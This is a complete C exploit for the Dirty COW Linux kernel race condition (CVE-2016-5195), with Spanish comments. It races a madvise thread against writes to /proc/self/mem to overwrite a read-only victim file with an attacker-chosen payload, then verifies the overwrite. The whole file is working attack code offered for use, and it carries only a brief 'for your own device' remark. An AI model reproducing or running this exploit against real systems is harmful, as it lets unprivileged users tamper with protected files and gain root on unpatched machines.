/*
 * dirtycow2.c - CVE-2016-5195 con la carrera real (dos hilos) y autoverificacion.
 * Uso: ./dirtycow2 <archivo_victima> <archivo_payload>
 * Un hilo machaca madvise(MADV_DONTNEED) mientras el principal escribe en
 * /proc/self/mem. Repite hasta que la lectura del archivo coincida.
 * Para tu propio dispositivo.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define PAGESZ 4096
#define MAX_INTENTOS 4000

static volatile int parar = 0;
static char *mapa;
static size_t mapa_len;

static void *hilo_madvise(void *arg)
{
    (void)arg;
    while (!parar) {
        madvise(mapa, mapa_len, MADV_DONTNEED);
        sched_yield();
    }
    return NULL;
}

static int coincide(const char *ruta, const char *payload, size_t plen)
{
    int fd = open(ruta, O_RDONLY);
    if (fd < 0)
        return 0;
    char buf[65536];
    ssize_t n = read(fd, buf, plen);
    close(fd);
    return n == (ssize_t)plen && memcmp(buf, payload, plen) == 0;
}

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "uso: %s <archivo_victima> <archivo_payload>\n", argv[0]);
        return 2;
    }

    int vfd = open(argv[1], O_RDONLY);
    if (vfd < 0) {
        perror("open victima");
        return 2;
    }
    struct stat st;
    if (fstat(vfd, &st) != 0) {
        perror("fstat");
        return 2;
    }

    int pfd = open(argv[2], O_RDONLY);
    if (pfd < 0) {
        perror("open payload");
        return 2;
    }
    static char payload[65536];
    ssize_t plen = read(pfd, payload, sizeof(payload));
    close(pfd);
    if (plen <= 0) {
        perror("read payload");
        return 2;
    }
    if (plen > st.st_size) {
        fprintf(stderr, "error: payload %ld > archivo %ld\n", (long)plen, (long)st.st_size);
        return 2;
    }

    if (coincide(argv[1], payload, plen)) {
        printf("YA ESTABA: el archivo ya contiene el payload\n");
        return 0;
    }

    mapa_len = (size_t)(((plen + PAGESZ - 1) / PAGESZ) * PAGESZ);
    mapa = mmap(NULL, mapa_len, PROT_READ, MAP_PRIVATE, vfd, 0);
    if (mapa == MAP_FAILED) {
        perror("mmap");
        return 2;
    }

    int mfd = open("/proc/self/mem", O_RDWR);
    if (mfd < 0) {
        perror("open /proc/self/mem");
        return 2;
    }

    pthread_t th;
    if (pthread_create(&th, NULL, hilo_madvise, NULL) != 0) {
        perror("pthread_create");
        return 2;
    }

    int intento;
    int ok = 0;
    for (intento = 1; intento <= MAX_INTENTOS; intento++) {
        size_t off = 0;
        while (off < (size_t)plen) {
            size_t chunk = ((size_t)plen - off) < PAGESZ ? ((size_t)plen - off) : PAGESZ;
            if (lseek(mfd, (off_t)(mapa + off), SEEK_SET) == (off_t)-1)
                break;
            if (write(mfd, payload + off, chunk) != (ssize_t)chunk)
                break;
            off += chunk;
        }
        if (coincide(argv[1], payload, plen)) {
            ok = 1;
            break;
        }
    }

    parar = 1;
    pthread_join(th, NULL);
    close(mfd);
    munmap(mapa, mapa_len);
    close(vfd);

    if (ok) {
        printf("ESCRITO Y VERIFICADO en el intento %d: %s\n", intento, argv[1]);
        return 0;
    }
    printf("FALLO tras %d intentos: el kernel no es vulnerable o el archivo no cambia\n", MAX_INTENTOS);
    return 1;
}
